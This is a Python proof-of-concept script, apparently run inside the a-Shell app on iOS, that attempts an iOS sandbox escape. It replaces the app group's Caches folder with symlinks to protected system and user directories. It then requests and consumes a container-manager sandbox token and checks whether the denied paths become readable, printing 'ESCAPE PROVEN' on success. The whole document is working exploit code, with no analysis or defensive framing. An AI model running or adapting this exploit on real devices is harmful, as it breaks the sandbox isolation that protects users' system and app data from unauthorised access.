#!/usr/bin/env python3
# wqfiles_port.py v13 — test SystemGroup children + before/after escape proof
import os, sys, ctypes, shutil

def p(*a): print(*a, flush=True)

GROUP_ID = "group.AsheKube.a-Shell"
GROUP_CONTAINER = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{GROUP_CONTAINER}/Library/Caches"

TARGETS = [
    "/private/var/mobile/Containers/Data/Application/B7ACAF8B-DA7A-4E98-A357-9D9B7B84359C",  # control (own)
    "/private/var/containers/Data/System",                                                  # System Data
    "/private/var/containers/Shared/SystemGroup",                                           # parent — expect no token
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.osanalytics",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.repair",
    "/private/var/mobile/Library",
    "/private/var/mobile/Library/Preferences",
    "/private/var/mobile/Library/Caches",
]

def try_listdir(path):
    try:
        items = os.listdir(path)
        return True, f"{len(items)} items", items[:3]
    except Exception as e:
        return False, str(e)[:100], []

def setup_symlink(target):
    try:
        if os.path.islink(CACHES): os.unlink(CACHES)
        elif os.path.isdir(CACHES): shutil.rmtree(CACHES)
        elif os.path.exists(CACHES): os.unlink(CACHES)
        os.makedirs(os.path.dirname(CACHES), exist_ok=True)
        os.symlink(target, CACHES)
        return True
    except Exception as e:
        p(f"    symlink err: {e}")
        return False

def restore_caches():
    try:
        if os.path.islink(CACHES): os.unlink(CACHES)
        elif os.path.isdir(CACHES): shutil.rmtree(CACHES)
        elif os.path.exists(CACHES): os.unlink(CACHES)
        os.makedirs(CACHES, exist_ok=True)
        return True
    except Exception as e:
        p(f"    restore err: {e}")
        return False

def main():
    p("=== v13 ===")

    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_operation_set_part.restype = None
    cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_operation_set_flags.restype = None
    cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_char_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    xpc.xpc_string_create.restype = ctypes.c_void_p
    xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    STD = 0x0000008000000000
    ALT = 0x0000000800000000

    def query_token(flags):
        q = cm.container_query_create()
        if not q: return None
        try:
            ident = xpc.xpc_string_create(GROUP_ID.encode())
            cm.container_query_set_class(q, 7)
            cm.container_query_set_group_identifiers(q, ident)
            cm.container_query_operation_set_part(q, 3)
            cm.container_query_operation_set_flags(q, flags)
            r = cm.container_query_get_single_result(q)
            if not r: return None
            return cm.container_copy_sandbox_token(r)
        finally:
            cm.container_query_free(q)

    p("\n[0] Restore Library/Caches to real directory (clean slate)")
    restore_caches()

    for target in TARGETS:
        p(f"\n[*] Target: {target}")
        before_ok, before_info, _ = try_listdir(target)
        p(f"    before: {'OK' if before_ok else 'DENIED'} — {before_info}")
        try:
            if not setup_symlink(target):
                continue
            tok = query_token(STD) or query_token(ALT)
            if not tok:
                p("    token: None (both flags failed)")
                continue
            p(f"    token: {tok[:40]!r}... (len={len(tok)})")
            handle = sb.sandbox_extension_consume(tok)
            p(f"    handle: {handle}")
            if handle < 0:
                p("    consume FAILED")
                continue
            after_ok, after_info, after_sample = try_listdir(target)
            p(f"    after:  {'OK' if after_ok else 'DENIED'} — {after_info}")
            if after_ok and not before_ok:
                p(f"    *** ESCAPE PROVEN *** sample={after_sample}")
            elif after_ok and before_ok:
                p("    (already accessible; not proof of escape)")
            else:
                p("    (still DENIED — token did not open target)")
        finally:
            restore_caches()

    p("\n=== done ===")

if __name__ == "__main__":
    main()
